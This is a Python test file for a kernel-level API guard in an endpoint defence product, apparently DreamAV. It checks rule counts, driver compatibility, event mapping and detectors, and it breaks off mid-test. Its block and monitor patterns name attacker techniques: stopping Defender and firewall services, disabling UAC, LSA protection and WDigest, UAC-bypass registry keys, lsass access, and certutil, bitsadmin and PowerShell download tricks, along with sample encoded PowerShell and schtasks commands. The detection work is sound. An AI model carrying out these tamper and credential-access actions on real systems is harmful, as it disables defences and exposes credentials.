    assert not any(r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
                   and r["target"] in key_targets
                   and r["operations"] in (ag.REG_OP_SAVE_KEY, ag.REG_OP_REPLACE_KEY)
                   for r in normalized)
    load_rules = [r for r in hive_rules if r["target"] == r"\Registry\*"]
    assert len(load_rules) == 2
    assert all(r["operations"] == ag.REG_OP_LOAD_KEY for r in load_rules)
    assert {r["value"] for r in load_rules} == {r"*\Temp\*", r"*\Users\*"}
    # Defensive copy: caller mutations never leak into module state.
    rules[0]["target"] = "tampered.exe"
    assert builtin_system_rules()[0]["target"] == "lsa*.exe"


def test_service_rejects_old_256_slot_driver():
    fake = FakeApiGuardClient(version={
        "driver_version": "1.7.3", "max_rules": 256})
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is False
    assert status["conflict"] == "driver_version_rule_capacity_too_small"
    assert "256 rule slots" in status["last_error"]
    assert "512-slot driver 1.8.1+ required" in status["last_error"]
    assert "set_rules" not in fake.calls and fake.closed is True


def test_round17_capacity_and_new_rules():
    import fnmatch

    rules = builtin_system_rules()
    assert len(rules) == 436 <= ag.MAX_OWNER_RULES == 480
    assert ag.MAX_RULES == 512 and ag.MAX_RULES - ag.MAX_OWNER_RULES == 32
    assert ag.MAX_RULES - len(rules) == 76
    assert ag.MAX_OWNER_RULES - len(rules) == 44

    # Round 17: Defender for Endpoint sensor is a core full-mask block target.
    core = {r["target"].lower(): r for r in rules
            if r["type"] == "process_access" and r["action"] == "block"
            and r["target"].lower() != "*"}
    assert core["*sense*.exe"]["access_mask"] == rulepack.PROCESS_STRIP_MASK
    assert core["*sense*.exe"]["caller"] == "*"
    assert core["*nissrv.exe"]["access_mask"] == rulepack.PROCESS_STRIP_MASK
    assert fnmatch.fnmatchcase("wdnissrv.exe", "*nissrv.exe")

    reg_blocks = {r["target"].lower() for r in rules
                  if r["type"] == "registry" and r["action"] == "block"}
    for target in (
        r"\registry\*\*software\*classes\*exefile\shell\*\command",
        r"\registry\*\*software\*classes\*ms-msdt\shell\open\command",
        r"\registry\*\*software\*classes\*search-ms\shell\open\command",
        r"\registry\*\*software\*classes\*folder\shell\open\command",
    ):
        assert target in reg_blocks
    value_blocks = {(r["target"].lower(), r["value"].lower()): r
                    for r in rules if r["type"] == "registry"
                    and r["action"] == "block" and r["value"]}
    enable_lua = value_blocks[(r"hklm\software\microsoft\windows\currentversion\policies\system",
                               "enablelua")]
    assert enable_lua["operations"] == ["set_value"]
    run_as_ppl = value_blocks[(r"hklm\system\*controlset*\control\lsa",
                               "runasppl*")]
    assert run_as_ppl["operations"] == ["set_value", "delete_value"]
    defender_disable = value_blocks[(r"hklm\software\*microsoft\windows defender*",
                                     "disable*")]
    assert defender_disable["operations"] == ["set_value"]
    assert fnmatch.fnmatchcase(
        r"hklm\software\policies\microsoft\windows defender", 
        r"hklm\software\*microsoft\windows defender*")
    assert fnmatch.fnmatchcase("disablerealtimemonitoring", "disable*")
    assert not fnmatch.fnmatchcase("puaprotection", "disable*")

    pc_blocks = {(r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create"
                 and r["action"] == "block" and r["caller"] == "*"}
    for target, value in (
        ("sc.exe", "*stop*mpssvc*"),
        ("sc.exe", "*stop*sense*"),
        ("net*.exe", "*stop*mpssvc*"),
        ("net*.exe", "*stop*wscsvc*"),
        ("net*.exe", "*stop*sense*"),
        ("p*w*sh*.exe", "*stop-service*mpssvc*"),
        ("p*w*sh*.exe", "*stop-service*firewall*"),
        ("p*w*sh*.exe", "*stop-service*wscsvc*"),
        ("p*w*sh*.exe", "*stop-service*sense*"),
        ("wmic.exe", "*process*call*create*mshta*"),
        ("wmic.exe", "*process*call*create*rundll32*"),
        ("wmic.exe", "*process*call*create*regsvr32*"),
        ("wmic.exe", "*process*call*create*script.exe*"),
    ):
        assert (target, value) in pc_blocks, (target, value)
    # Startup demotion rules were folded into ControlSet-wildcard Start blocks.
    reg_start_blocks = {
        (r["target"].lower(), r["value"].lower())
        for r in rules if r["type"] == "registry" and r["action"] == "block"
        and r["value"] == "Start"
    }
    for service in ("windefend", "mpssvc", "wscsvc", "sense",
                    "appidsvc", "securityhealthservice"):
        assert (fr"hklm\system\*controlset*\services\{service}", "start") in reg_start_blocks
    for retired in (
        ("sc.exe", "*config*mpssvc*start*=*disabled*"),
        ("sc.exe", "*config*sense*start*=*disabled*"),
        ("p*w*sh*.exe", "*set-service*mpssvc*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*mpssvc*"),
        ("p*w*sh*.exe", "*set-service*firewall*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*firewall*"),
        ("p*w*sh*.exe", "*set-service*wscsvc*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*wscsvc*"),
        ("p*w*sh*.exe", "*set-service*sense*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*sense*"),
    ):
        assert retired not in pc_blocks, retired

    # Service key deletion is protected at the registry callback (covers all
    # deletion methods); command-line sc delete patterns are retired.
    delete_key_targets = {
        r["target"].lower() for r in rules
        if r["type"] == "registry" and r["action"] == "block"
        and r["operations"] == ["delete_key"]
    }
    for service in ("windefend", "wdnissvc", "wdfilter", "wdnisdrv", "sense",
                    "mpssvc", "wscsvc", "appidsvc", "eventlog", "bfe",
                    "securityhealthservice", "trustedinstaller"):
        assert (fr"hklm\system\*controlset*\services\{service}"
                in delete_key_targets), service
    assert not any(t == "sc.exe" and "delete" in v for t, v in pc_blocks)

    # Display-name coverage for Stop-Service and PowerShell firewall tamper;
    # startup demotion is handled by the registry Start block instead.
    for display in ("Windows Defender Firewall", "Microsoft Defender Antivirus Service"):
        assert fnmatch.fnmatchcase(
            f'powershell -Command Stop-Service -DisplayName "{display}" -Force'.lower(),
            "*stop-service*defend*")
    assert fnmatch.fnmatchcase(
        'powershell -Command Set-Service -DisplayName "Microsoft Defender Antivirus Service" '
        '-StartupType Stop'.lower(), "*set-service*defend*stop*")
    assert fnmatch.fnmatchcase(
        'powershell -Command Stop-Service -DisplayName "Windows Defender Firewall" -Force'.lower(),
        "*stop-service*firewall*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Set-Service -Name WinDefend -StartupType Automatic".lower(),
        "*set-service*defend*stop*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Stop-Service Spooler".lower(), "*stop-service*mpssvc*")

    pc_monitors = {(r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create"
                   and r["action"] == "monitor"}
    for target, value in (
        ("wmic.exe", "*process*call*create*"),
        ("schtasks.exe", "* /create*"),
        ("certutil.exe", "*://*"),
        ("bitsadmin.exe", "*transfer*"),
        ("p*w*sh*.exe", "*windowstyle hidden*"),
        ("p*w*sh*.exe", "*downloadstring*"),
        ("p*w*sh*.exe", "*downloadfile*"),
    ):
        assert (target, value) in pc_monitors, (target, value)
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules
                      if r["type"] == "kernel_image"}
    assert (r"*\programdata\*", "kernel") in image_monitors
    thread_targets = {r["target"].lower() for r in rules
                      if r["type"] == "thread_create"}
    for target in ("*sense*.exe", "*securityhealthservice.exe",
                   "*smartscreen.exe", "*logonui.exe", "*consent.exe", "*dwm.exe"):
        assert target in thread_targets


def test_service_start_claims_system_tenant_and_uploads_builtin_rules():
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, mode="monitor", poll_interval=0.1)
    assert status["owned"] is True and status["running"] is False
    assert status["ready"] and status["active"] and not status["degraded"]
    assert status["tenant"] == "system" and status["owner_id"] == 0
    assert fake.open_fallback is False
    assert fake.anchor_pid == os.getpid()
    assert fake.mode == "monitor"
    assert len(fake.rules) == 436
    assert fake.rules[0]["owner_id"] == ag.OWNER_SYSTEM
    assert status["builtin_rule_count"] == 436
    assert status["rule_count"] == 436
    assert status["max_rules"] == 512 and status["max_owner_rules"] == 480
    assert status["reserved_rules"] == 32
    assert status["events_per_owner"] == 64
    assert status["callback_mask"] == 0x3F
    # start must drain stale events of its own tenant only after uploading rules.
    assert fake.calls.index("set_anchor:%d" % os.getpid()) < fake.calls.index("set_rules")
    assert fake.calls.index("set_rules") < fake.calls.index("clear_events")


def test_service_refuses_existing_other_anchor_without_mutating():
    fake = FakeApiGuardClient(anchor_pid=99999)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is True
    assert "system_tenant_anchored_by_other_pid:99999" == status["conflict"]
    for forbidden in ("set_rules", "clear_rules", "clear_events"):
        assert forbidden not in fake.calls
    assert not any(c.startswith("set_mode") or c.startswith("set_anchor") for c in fake.calls)
    assert fake.closed is True


def test_service_rejects_legacy_single_tenant_driver():
    fake = FakeApiGuardClient(version={"driver_version": "1.1.0", "max_owners": 1,
                                        "events_per_owner": 128})
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is False
    assert status["conflict"] == "driver_version_not_multi_tenant"
    assert "1.1.0" in status["last_error"]
    assert "set_rules" not in fake.calls and fake.closed is True


def test_service_open_denied_reports_not_admin_or_unavailable():
    fake = FakeApiGuardClient(fail_open=ag.ERROR_ACCESS_DENIED)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["available"] is False and status["owned"] is False
    assert status["conflict"] == "driver_not_available_or_not_admin"
    assert "open denied" in status["last_error"]
    assert fake.closed is True


@pytest.mark.parametrize("preexisting_anchor", [False, True])
def test_service_capacity_conflict_releases_only_new_anchor(preexisting_anchor):
    anchor_before = os.getpid() if preexisting_anchor else 0
    fake = FakeApiGuardClient(fail_set_rules=1450, anchor_pid=anchor_before)
    fake.rules, fake.events = [{"prior": True}], [{"prior": True}]
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, mode="block")
    assert status["owned"] is False
    assert status["conflict"] == "shared_rule_capacity_exhausted"
    # An unsuccessful upload did not establish ownership of any prior rules/events.
    assert "set_rules" in fake.calls
    assert not any(c.startswith(("set_mode:", "clear_")) for c in fake.calls)
    assert fake.rules == fake.events == [{"prior": True}]
    assert ("set_anchor:0" in fake.calls) != preexisting_anchor
    assert fake.anchor_pid == anchor_before
    assert fake.closed is True


def test_service_poll_mode_refresh_rules_and_stop_cleanup():
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake)
    assert service.start(mode="monitor", poll_interval=0.1, start_thread=False)["owned"]
    fake.events.extend([
        _kernel_process_event(),
        _kernel_process_event(type="registry", target="HKLM\\Software\\Test",
                              extra="Val", action="monitor", blocked=False,
                              result_status=0),
    ])
    events = service.poll_once()
    assert len(events) == 2 and events[0]["type"] == "process_access"
    status = service.status()
    assert status["stats"]["events"] == 2 and status["stats"]["polls"] == 1
    assert status["event_dropped"] == 0
    assert status["blocked_total"] == 1
    assert service.apply_mode("block")["mode"] == "block"
    assert fake.mode == "block"
    custom = [{"type": "registry", "action": "monitor", "caller": "*",
               "target": r"HKCU\Software\Custom", "operations": ["set_value"]}]
    refreshed = service.refresh_rules(custom)
    assert refreshed["rule_count"] == 1 and refreshed["builtin_rule_count"] == 1
    assert fake.rules[0]["target"].lower().startswith("\\registry\\user\\")
    stopped = service.stop()
    assert stopped["owned"] is False and stopped["running"] is False
    assert fake.mode == "monitor" and fake.rules == [] and fake.anchor_pid == 0
    assert fake.closed is True
    assert service.poll_once() == []
    # Calling stop again is safe and must not touch the fake client again.
    count = len(fake.calls)
    service.stop()
    assert len(fake.calls) == count


def test_kernel_event_mapping_and_audit_event_validate():
    raw = _kernel_process_event()
    api = kernel_event_to_api_call(raw)
    assert api["source"] == "dreamav-api-guard-kernel"
    assert api["api"] == "NtOpenProcess"
    assert api["pid"] == 4321 and api["target_pid"] == 500
    assert api["target_image"].endswith("lsass.exe")
    assert api["desired_access"] == 0x1010 and api["blocked"] is True
    assert api["object"]["kernel_guard_owner"] == "system"
    audit = kernel_event_audit(raw)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["severity"] == "high" and audit["verdict"] == "malicious"
    assert audit["source"] == "dreamav-api-guard-kernel"
    assert "guard:kernel_api_guard:system" in audit["labels"]
    assert audit["object"]["blocked"] is True

    would = _kernel_process_event(blocked=False, result_status=0,
                                  applied_access=0x1010, flags=ag.EVENT_FLAG_WOULD_BLOCK << 8,
                                  flag_names=["would_block"])
    audit_would = kernel_event_audit(would)
    assert audit_would["action"] == "kernel_api_guard_would_block"
    assert audit_would["verdict"] == "suspicious"
    api_would = kernel_event_to_api_call(would)
    assert api_would["blocked"] is False and api_would["desired_access"] == 0x1010

    legacy_would = _kernel_process_event(
        blocked=True, result_status=ag.STATUS_ACCESS_DENIED,
        applied_access=0, flags=ag.EVENT_FLAG_WOULD_BLOCK,
        flag_names=[])
    legacy_api = kernel_event_to_api_call(legacy_would)
    legacy_audit = kernel_event_audit(legacy_would)
    assert legacy_api["blocked"] is False
    assert legacy_api["object"]["kernel_guard_would_block"] is True
    assert legacy_audit["action"] == "kernel_api_guard_would_block"

    registry = kernel_event_to_api_call(_kernel_process_event(
        type="registry", action="monitor", owner_id=1, owner="partner",
        target="HKLM\\Software\\Run", extra="Evil", blocked=False))
    assert registry["api"] == "NtSetValueKey"
    assert registry["registry_path"] == "HKLM\\Software\\Run"
    assert registry["value_name"] == "Evil"
    assert registry["object"]["kernel_guard_owner_id"] == 1
    create = kernel_event_to_api_call(_kernel_process_event(
        type="process_create", extra="powershell.exe -enc AAAA"))
    assert create["api"] == "NtCreateUserProcess"
    assert create["command_line"] == "powershell.exe -enc AAAA"
    assert kernel_event_to_api_call({"type": "unknown"}) is None


def test_kernel_registry_hive_event_mapping_and_audit():
    hive_file = r"\??\C:\Users\Public\evil.hiv"
    cases = [
        ("load_key", "NtLoadKey", hive_file, "", "hive_file"),
        ("unload_key", "NtUnloadKey", "", "", "hive_file"),
        ("replace_key", "NtReplaceKey", hive_file, "", "hive_file"),
        ("save_key", "NtSaveKey", hive_file, "", "hive_file"),
        ("restore", "NtRestoreKey", hive_file, "", "hive_file"),
        ("set_security", "NtSetKeySecurity", "", "", ""),
        ("rename_key", "NtRenameKey", "NewKeyName", "NewKeyName", "new_name"),
    ]
    for op_name, api_name, extra, new_name, field in cases:
        raw = _kernel_registry_event(
            action="monitor", blocked=False, result_status=0,
            operation_names=[op_name], extra=extra,
            target=r"HKCU\Software\DreamAVApiGuardHiveTest")
        mapped = kernel_event_to_api_call(raw)
        assert mapped["api"] == api_name, (op_name, mapped)
        assert mapped["value_name"] == "", (op_name, mapped)
        if field == "hive_file":
            assert mapped["object"].get("hive_file", "") == extra
            assert "new_name" not in mapped["object"]
        elif field == "new_name":
            assert mapped["object"]["new_name"] == new_name
            assert "hive_file" not in mapped["object"]
        else:
            assert "hive_file" not in mapped["object"] and "new_name" not in mapped["object"]

    load_raw = _kernel_registry_event(
        action="block", operation_names=["load_key"], extra=hive_file,
        target=r"\Registry\Machine\DreamAVApiGuardHiveTest")
    audit = kernel_event_audit(load_raw)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["hive_file"] == hive_file
    assert audit["object"]["new_name"] == ""
    assert audit["object"]["target_display"] == (
        r"\Registry\Machine\DreamAVApiGuardHiveTest (" + hive_file + ")")

    rename_audit = kernel_event_audit(_kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation_names=["rename_key"], extra="NewKeyName"))
    assert rename_audit["object"]["new_name"] == "NewKeyName"
    assert rename_audit["object"]["target_display"].endswith(
        r"HKCU\Software\Classes\ms-settings\Shell\Open\command -> NewKeyName")


def test_kernel_registry_query_event_mapping_and_audit():
    cases = [
        ("query_key", "NtQueryKey", "", ""),
        ("query_value", "NtQueryValueKey", "Secret", "Secret"),
        ("enumerate_key", "NtEnumerateKey", "", ""),
        ("enumerate_value", "NtEnumerateValueKey", "", ""),
    ]
    for op_name, api_name, extra, value_name in cases:
        raw = _kernel_registry_event(
            action="monitor", blocked=False, result_status=0,
            operation_names=[op_name], extra=extra,
            target=r"\Registry\Machine\SECURITY\Policy\Secrets")
        mapped = kernel_event_to_api_call(raw)
        assert mapped["api"] == api_name, (op_name, mapped)
        assert mapped["value_name"] == value_name
        assert mapped["registry_path"] == r"\Registry\Machine\SECURITY\Policy\Secrets"
        assert mapped["object"]["operation_names"] == [op_name]
        assert "hive_file" not in mapped["object"]
        assert "new_name" not in mapped["object"]

    blocked = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_QUERY_VALUE,
        operation_names=["query_value"], extra="Default",
        target=r"HKCU\Software\DreamAVApiGuardQueryTest")
    audit = kernel_event_audit(blocked)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["target_display"] == (
        r"HKCU\Software\DreamAVApiGuardQueryTest\Default")
    assert audit["object"]["hive_file"] == ""
    assert "api_guard_type:registry" in audit["labels"]
    assert "api_guard_operation:4096" in audit["labels"]


def test_kernel_registry_170_event_mapping_and_audit():
    blocked = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_SET_INFORMATION_KEY,
        operation_names=["set_information_key"],
        target=r"\Registry\Machine\SAM\SAM\Domains\Account")
    mapped = kernel_event_to_api_call(blocked)
    assert mapped["api"] == "NtSetInformationKey"
    assert mapped["value_name"] == ""
    assert mapped["registry_path"] == r"\Registry\Machine\SAM\SAM\Domains\Account"
    audit = kernel_event_audit(blocked)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["object"]["target_display"].endswith(
        r"\Registry\Machine\SAM\SAM\Domains\Account")
    assert "api_guard_operation:65536" in audit["labels"]

    opened = _kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation=ag.REG_OP_OPEN_KEY, operation_names=["open_key"],
        original_access=0x20019, applied_access=0x20019,
        target=r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")
    mapped_open = kernel_event_to_api_call(opened)
    assert mapped_open["api"] == "NtOpenKey"
    assert mapped_open["object"]["desired_access"] == 0x20019
    assert mapped_open["object"]["applied_access"] == 0x20019
    audit_open = kernel_event_audit(opened)
    assert audit_open["object"]["original_access"] == 0x20019
    assert audit_open["object"]["applied_access"] == 0x20019
    assert audit_open["object"]["target_display"].endswith(
        r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")

    blocked_open = _kernel_registry_event(
        action="block", blocked=True, result_status=0xC0000022,
        operation=ag.REG_OP_OPEN_KEY, operation_names=["open_key"],
        original_access=0x20019, applied_access=0,
        target=r"\Registry\Machine\SOFTWARE\DreamAVOpenTest")
    assert kernel_event_to_api_call(blocked_open)["object"]["applied_access"] == 0

    security = _kernel_registry_event(
        action="monitor", blocked=False, result_status=0,
        operation=ag.REG_OP_QUERY_SECURITY, operation_names=["query_security"],
        target=r"\Registry\Machine\SECURITY\Policy\Secrets")
    mapped_security = kernel_event_to_api_call(security)
    assert mapped_security["api"] == "NtQuerySecurityObject"
    assert mapped_security["value_name"] == ""
    assert "desired_access" not in mapped_security["object"]


def test_manager_auto_mode_tracks_guard_mode_and_ingests_kernel_events():
    fake = FakeApiGuardClient()
    emitted: list[dict] = []
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        on_event=emitted.append, kernel_client_factory=lambda: fake)
    status = manager.start_kernel_guard()
    assert status["owned"] is True
    assert fake.mode == "monitor"
    assert status["anchor_pid"] == os.getpid()
    assert manager.status()["kernel_policy"] == {
        "enabled": True, "mode": "auto", "effective_mode": "monitor",
        "anchor": True, "builtin_rules": True, "poll_interval": 0.1,
    }

    # auto: guard protect -> driver block; explicit override respected.
    manager.configure({"mode": "protect"})
    assert fake.mode == "block"
    assert manager.status()["kernel_policy"]["effective_mode"] == "block"
    manager.configure({"kernel_guard_mode": "monitor"})
    assert fake.mode == "monitor"
    assert manager.kernel_guard_status()["requested_mode"] == "monitor"
    assert manager.kernel_guard_status()["mode"] == "monitor"
    manager.set_kernel_guard_mode("block")
    assert fake.mode == "block"
    # Custom system-tenant rules survive mode synchronization.
    custom = [{"type": "registry", "action": "monitor", "caller": "*",
               "target": r"HKCU\Software\MainCustom", "operations": ["set_value"]}]
    manager.refresh_kernel_rules(custom)
    assert len(fake.rules) == 1 and manager.status()["kernel_policy"]["builtin_rules"] is False
    manager.set_kernel_guard_mode("auto")
    assert fake.mode == "block" and len(fake.rules) == 1
    # Explicit builtin toggle re-installs DreamAV's 436 built-in system rules.
    manager.configure({"kernel_guard_builtin_rules": True})
    assert len(fake.rules) == 436 and manager.status()["kernel_policy"]["builtin_rules"] is True
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_mode": "off"})
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_poll_interval": 0.01})
    with pytest.raises(ValueError):
        manager.configure({"kernel_guard_enabled": "yes"})

    # Kernel credential access event flows into behavior chain + audit event.
    result = manager.ingest_kernel_event(_kernel_process_event())
    assert result["ok"] is True
    assert result["events"], "kernel event should trigger credential_access finding"
    assert result["events"][0]["event"] == "api_call"
    assert result["events"][0]["subject"]["pid"] == 4321
    assert result["events"][0]["object"]["api"] == "NtOpenProcess"
    assert result["audit"]["event"] == "kernel_api_guard_event"
    assert result["audit"]["action"] == "kernel_api_guard_blocked"
    assert any(e.get("event") == "api_call" for e in emitted)
    assert any(e.get("event") == "kernel_api_guard_event" for e in emitted)
    # Invalid event is counted, never raises.
    bad = manager.ingest_kernel_event({"type": "nope"})
    assert bad["ok"] is False
    assert manager.status()["stats"]["kernel_invalid"] == 1

    # Disabling kernel guard stops session and releases tenant 0 only.
    manager.configure({"kernel_guard_enabled": False})
    stopped = manager.kernel_guard_status()
    assert stopped["owned"] is False and stopped["running"] is False
    assert fake.mode == "monitor" and fake.rules == [] and fake.anchor_pid == 0
    assert manager.start_kernel_guard()["owned"] is False


def test_kernel_registry_and_process_events_close_behavior_chain_loop():
    fake = FakeApiGuardClient()
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        kernel_client_factory=lambda: fake)
    cases = [
        (_kernel_registry_event(), "uac_bypass"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
            extra="Shell"), "persistence_abuse"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKCU\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
            extra="(Default)"), "com_hijack"),
        (_kernel_registry_event(
            type="registry", action="monitor", blocked=False, result_status=0,
            target=r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc",
            extra="ImagePath"), "persistence_abuse"),
        (_kernel_registry_event(
            type="registry", action="block", blocked=True,
            target=r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe",
            extra="Debugger"), "persistence_abuse"),
        (_kernel_process_event(
            type="process_create", action="block",
            target=r"C:\Windows\System32\schtasks.exe",
            extra='schtasks.exe /create /tn X /tr "powershell.exe -EncodedCommand AAAA"'),
         "scheduled_task_abuse"),
    ]
    for index, (row, expected_detector) in enumerate(cases):
        row["caller_pid"] = 4300 + index  # avoid same-process cooldown dedupe
        result = manager.ingest_kernel_event(row)
        assert result["ok"] is True, row
        assert result["audit"]["event"] == "kernel_api_guard_event"
        detectors = {e.get("object", {}).get("detector")
                     for e in result["events"] if e.get("event") == "api_call"}
        assert expected_detector in detectors, (expected_detector, result["events"])
    stats = manager.status()["stats"]
    assert stats["kernel_events"] == len(cases)
    assert stats["kernel_findings"] >= len(cases)


def test_kernel_image_and_thread_create_hooks_map_and_close_behavior_chain():
    image_rule = ag.normalize_rule({
        "type": "kernel_image", "action": "monitor", "caller": "*",
        "target": r"*\Temp\*", "value": "kernel", "operations": ["load"],
    })
    assert image_rule["type"] == ag.RULE_KERNEL_IMAGE
    assert image_rule["operations"] == ag.IMAGE_OP_LOAD
    thread_rule = ag.normalize_rule({
        "type": "thread_create", "action": "monitor", "caller": r"*\Temp\*",
        "target": "*", "operations": ["create"],
    })
    assert thread_rule["type"] == ag.RULE_THREAD_CREATE
    assert thread_rule["operations"] == ag.THREAD_OP_CREATE
    for bad in (
        {"type": "kernel_image", "action": "block", "target": r"*\Temp\*", "value": "kernel"},
        {"type": "thread_create", "action": "block", "target": "*"},
        {"type": "kernel_image", "action": "monitor", "target": "*", "value": "other"},
        {"type": "thread_create", "action": "monitor", "target": "*", "value": "x"},
        {"type": "thread_create", "action": "monitor", "target": "*", "operations": ["load"]},
    ):
        with pytest.raises(ValueError):
            ag.normalize_rule(bad)

    image_event = _kernel_process_event(
        type="kernel_image", type_code=ag.RULE_KERNEL_IMAGE,
        action="monitor", action_code=ag.ACTION_MONITOR, blocked=False,
        result_status=0, original_access=0, applied_access=0,
        operation=ag.IMAGE_OP_LOAD, operation_names=["load"],
        caller_pid=5101, target_pid=0,
        caller=r"C:\Windows\System32\services.exe",
        target=r"\SystemRoot\Temp\evil.sys", extra="kernel",
    )
    api = kernel_event_to_api_call(image_event)
    assert api["api"] == "NtLoadDriver" and api["driver_path"] == r"\SystemRoot\Temp\evil.sys"
    assert api["object"]["image_kind"] == "kernel"
    audit = kernel_event_audit(image_event)
    p.validate_event(audit)
    assert audit["category"] == "driver" and audit["object"]["type"] == "kernel_image"
    manager = ApiDefenseManager(
        {"mode": "monitor", "kernel_guard_poll_interval": 0.1},
        kernel_client_factory=lambda: FakeApiGuardClient())
    image_result = manager.ingest_kernel_event(image_event)
    assert image_result["ok"] is True, image_result
    assert image_result["audit"]["event"] == "kernel_api_guard_event"
    detectors = {e.get("object", {}).get("detector")
                 for e in image_result["events"] if e.get("event") == "api_call"}
    assert "driver_load_abuse" in detectors, image_result["events"]

    thread_event = _kernel_process_event(
        type="thread_create", type_code=ag.RULE_THREAD_CREATE,
        action="monitor", action_code=ag.ACTION_MONITOR, blocked=False,
        result_status=0, original_access=0, applied_access=0,
        operation=ag.THREAD_OP_CREATE, operation_names=["create"],
        caller_pid=5102, target_pid=500,
        caller=r"C:\Users\Public\dropper.exe",
        target=r"C:\Windows\System32\lsass.exe", extra="7788",
    )
    api_thread = kernel_event_to_api_call(thread_event)
    assert api_thread["api"] == "NtCreateThreadEx"
    assert api_thread["thread_id"] == 7788 and api_thread["remote"] is True
    assert api_thread["target_image"].endswith("lsass.exe")
    audit_thread = kernel_event_audit(thread_event)
    p.validate_event(audit_thread)
    assert audit_thread["category"] == "process"
    assert audit_thread["object"]["type"] == "thread_create"
    thread_result = manager.ingest_kernel_event(thread_event)
    assert thread_result["ok"] is True, thread_result
    assert thread_result["audit"]["event"] == "kernel_api_guard_event"

def test_round18_high_confidence_rules_and_false_positive_guards():
    import fnmatch

    rules = builtin_system_rules()
    assert len(rules) == 436
    assert ag.MAX_RULES - len(rules) == 76

    # process_access: Sense helper processes are full-mask block targets.
    core = {(r["target"].lower(), r["access_mask"]) for r in rules
            if r["type"] == "process_access" and r["action"] == "block"}
    assert ("*sense*.exe", rulepack.PROCESS_STRIP_MASK) in core
    assert ("lsa*.exe", rulepack.PROCESS_STRIP_MASK) in core

    # registry blocks: logon shell hijack, WDigest cleartext credentials and
    # executable file-class command handlers.
    reg_blocks = {r["target"].lower() for r in rules
                  if r["type"] == "registry" and r["action"] == "block"}
    for target in (
        r"hklm\software\microsoft\windows nt\currentversion\winlogon",
        r"hklm\system\*controlset*\control\securityproviders\wdigest",
        r"\registry\*\*software\*classes\*batfile\shell\open\command",
        r"\registry\*\*software\*classes\*cmdfile\shell\open\command",
        r"\registry\*\*software\*classes\*comfile\shell\open\command",
        r"\registry\*\*software\*classes\*piffile\shell\open\command",
        r"\registry\*\*software\*classes\*scrfile\shell\open\command",
    ):
        assert target in reg_blocks, target
    value_blocks = {(r["target"].lower(), r["value"].lower(), tuple(r["operations"]))
                    for r in rules if r["type"] == "registry"
                    and r["action"] == "block" and r["value"]}
    assert (r"hklm\software\microsoft\windows nt\currentversion\winlogon",
            "shell", ("set_value",)) in value_blocks
    assert (r"hklm\system\*controlset*\control\securityproviders\wdigest",
            "useLogonCredential".lower(), ("set_value",)) in value_blocks

    # registry monitors: user+machine policy keys, Winlogon subtree (folded
    # SpecialAccounts monitor), print drivers.
    reg_monitors = {r["target"].lower() for r in rules
                    if r["type"] == "registry" and r["action"] == "monitor"}
    assert r"\registry\*\*software\microsoft\windows\currentversion\policies\explorer" in reg_monitors
    winlogon_mon = r"hklm\software\microsoft\windows nt\currentversion\winlogon*"
    assert winlogon_mon in reg_monitors
    assert not any("specialaccounts" in t for t in reg_monitors)
    assert r"hklm\system\*controlset*\control\print\environments*" in reg_monitors

    pc_blocks = {(r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create"
                 and r["action"] == "block"}
    for target, value in (
        ("sc.exe", "*stop*defend*"),
        ("sc.exe", "*stop*wscsvc*"),
        ("sc.exe", "*stop*mpssvc*"),
        ("sc.exe", "*stop*sense*"),
        ("sc.exe", "*stop*security*service*"),
        ("p*w*sh*.exe", "*stop-service*defend*"),
        ("p*w*sh*.exe", "*stop-service*mpssvc*"),
        ("p*w*sh*.exe", "*stop-service*firewall*"),
        ("p*w*sh*.exe", "*stop-service*wscsvc*"),
        ("p*w*sh*.exe", "*stop-service*sense*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable*1*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable*true*"),
